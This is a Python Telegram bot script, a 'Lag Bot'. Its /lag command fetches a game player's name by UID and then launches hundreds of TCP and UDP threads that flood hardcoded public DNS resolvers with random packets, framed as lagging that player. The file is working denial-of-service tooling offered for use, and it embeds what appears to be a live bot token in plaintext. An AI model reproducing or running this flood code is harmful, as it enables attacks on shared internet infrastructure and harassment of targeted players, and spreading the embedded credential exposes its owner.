import asyncio
import aiohttp
import threading
import time
import os
import random
import socket
import sys
import traceback


BOT_TOKEN = "8163345120:AAEBYodRZpwm-HvwiMFAN-ybudGizgri_7k"
API_URL = "https://nirob-x-info.vercel.app/info?uid="

LAG_START_DELAY = 30         
TCP_THREADS = 200            
UDP_THREADS = 100             
PACKET_SIZE = 4096            

TARGETS = [
    ("1.1.1.1", 80), ("8.8.8.8", 53), ("9.9.9.9", 53),
    ("208.67.222.222", 53), ("1.0.0.1", 80), ("8.8.4.4", 53),
]

lag_active = False
lag_stop_flag = False
lag_threads = []
lag_target_uid = None
lag_target_name = None
lag_pending_task = None


async def get_player_name(uid: str) -> str:
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as s:
            async with s.get(f"{API_URL}{uid}") as r:
                if r.status != 200:
                    return f"Unknown ({uid})"
                try:
                    j = await r.json(content_type=None)
                except Exception:
                    return f"Unknown ({uid})"
                basic = j.get("basicInfo") or j.get("basic_info") or {}
                nick = basic.get("nickname") or basic.get("name")
                if nick and isinstance(nick, str) and nick.strip():
                    return nick.strip()
                cap = j.get("captainBasicInfo") or {}
                nick = cap.get("nickname")
                if nick and isinstance(nick, str) and nick.strip():
                    return nick.strip()
                for key in ["nickname", "name", "player_name", "ign"]:
                    if key in j and isinstance(j[key], str) and j[key].strip():
                        return j[key].strip()
                return f"Unknown ({uid})"
    except Exception:
        return f"Error ({uid})"


def tcp_flood():
    while not lag_stop_flag:
        try:
            host, port = random.choice(TARGETS)
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((host, port))
            for _ in range(100):
                if lag_stop_flag:
                    break
                s.sendall(os.urandom(PACKET_SIZE))
            s.close()
        except Exception:
            pass

def udp_flood():
    while not lag_stop_flag:
        try:
            host, port = random.choice(TARGETS)
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(1)
            for _ in range(100):
                if lag_stop_flag:
                    break
                s.sendto(os.urandom(PACKET_SIZE), (host, port))
            s.close()
        except Exception:
            pass

def start_lag_threads():
    global lag_threads, lag_active, lag_stop_flag
    lag_stop_flag = False
    lag_threads = []
    for _ in range(TCP_THREADS):
        t = threading.Thread(target=tcp_flood, daemon=True)
        t.start()
        lag_threads.append(t)
    for _ in range(UDP_THREADS):
        t = threading.Thread(target=udp_flood, daemon=True)
        t.start()
        lag_threads.append(t)
    lag_active = True

def stop_lag_threads():
    global lag_active, lag_stop_flag, lag_pending_task
    lag_stop_flag = True
    lag_active = False
    lag_threads.clear()
    if lag_pending_task and not lag_pending_task.done():
        try:
            lag_pending_task.cancel()
        except Exception:
            pass
    lag_pending_task = None


async def send_message(session, chat_id, text):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": chat_id, "text": text}
    try:
        async with session.post(url, json=payload) as r:
            if r.status != 200:
                resp = await r.text()
                print(f"[TG] send failed ({r.status}): {resp[:200]}")
    except Exception as e:
        print(f"[TG] send exception: {e}")

async def delayed_lag_start(session, chat_id, uid, name):
    global lag_target_uid, lag_target_name
    try:
        await asyncio.sleep(LAG_START_DELAY)
        start_lag_threads()
        lag_target_uid = uid
        lag_target_name = name
        await send_message(session, chat_id,
            f" Lag started \n"
            f"Player: {name}\n"
            f"UID: {uid}\n"
            f"DONE")
    except asyncio.CancelledError:
        pass

async def handle_update(session, update):
    global lag_active, lag_pending_task
    try:
        msg = update.get("message", {})
        text = msg.get("text", "").strip()
        chat_id = msg.get("chat", {}).get("id")
        if not text or not chat_id:
            return

        print(f"[TG] Received: {text} from chat {chat_id}")

        parts = text.split()
        cmd = parts[0].lower()

        if cmd == "/start":
            await send_message(session, chat_id,
                " Lag Bot\n\n"
                "Commands:\n"
                "/lag <UID> - start lag \n"
                "/stop <UID> - stop lag\n"
                "/status - show status")

        elif cmd == "/lag":
            if len(parts) < 2:
                await send_message(session, chat_id, "Usage: /lag <UID>")
                return
            uid = parts[1]

            if lag_active:
                await send_message(session, chat_id,
                    f"Lag already active on {lag_target_name or '?'}\n"
                    f"Use /stop first.")
                return
            if lag_pending_task and not lag_pending_task.done():
                await send_message(session, chat_id,
                    "A lag start is already pending.\n"
                    "Use /stop to cancel.")
                return

            await send_message(session, chat_id, f"Wait... fetching {uid}")
            name = await get_player_name(uid)
            await send_message(session, chat_id,
                f"Done\n"
                f"Player: {name}\n"
                f"UID: {uid}\n"
                f" Lag will start wait")
            lag_pending_task = asyncio.create_task(delayed_lag_start(session, chat_id, uid, name))

        elif cmd == "/stop":
            if len(parts) < 2:
                await send_message(session, chat_id, "Usage: /stop <UID>")
                return
            uid = parts[1]

            if lag_pending_task and not lag_pending_task.done():
                try:
                    lag_pending_task.cancel()
                except Exception:
                    pass
                lag_pending_task = None
                name = await get_player_name(uid)
                await send_message(session, chat_id,
                    f"Done\n"
                    f"Sending lag cancelled\n"
                    f"Player: {name}\n"
                    f"UID: {uid}")
                return

            if not lag_active:
                await send_message(session, chat_id, "No active lag.")
                return

            name = await get_player_name(uid)
            stop_lag_threads()
            await send_message(session, chat_id,
                f"Done\n"
                f"Lag stopped\n"
                f"Player: {name}\n"
                f"UID: {uid}")

        elif cmd == "/status":
            if lag_active:
                status = f" Active on {lag_target_name}"
            elif lag_pending_task and not lag_pending_task.done():
                status = " Sending "
            else:
                status = "Stopped"
            await send_message(session, chat_id,
                f"Status: {status}\n"
                f"Threads: {len(lag_threads)}")

    except Exception as e:
        print(f"[TG] handle_update error: {e}")
        traceback.print_exc()

async def poll_updates():
    offset = 0
    async with aiohttp.ClientSession() as session:
        try:
            async with session.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getMe", timeout=aiohttp.ClientTimeout(total=10)) as r:
                j = await r.json()
                if j.get("ok"):
                    print(f"[BOT] Connected as @{j['result'].get('username')}")
                else:
                    print(f"[BOT] getMe failed: {j}")
                    return
        except Exception as e:
            print(f"[BOT] getMe exception: {e}")
            return

        print("[BOT] Polling updates...")
        while True:
            try:
                url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates?offset={offset}&timeout=30"
                async with session.get(url, timeout=aiohttp.ClientTimeout(total=35)) as r:
                    if r.status != 200:
                        print(f"[BOT] getUpdates HTTP {r.status}")
                        await asyncio.sleep(5)
                        continue
                    data = await r.json()
                    for update in data.get("result", []):
                        offset = update["update_id"] + 1
                        await handle_update(session, update)
            except Exception as e:
                print(f"[BOT] poll error: {e}")
                await asyncio.sleep(5)

if __name__ == "__main__":
    try:
        asyncio.run(poll_updates())
    except KeyboardInterrupt:
        print("\n[BOT] Stopped")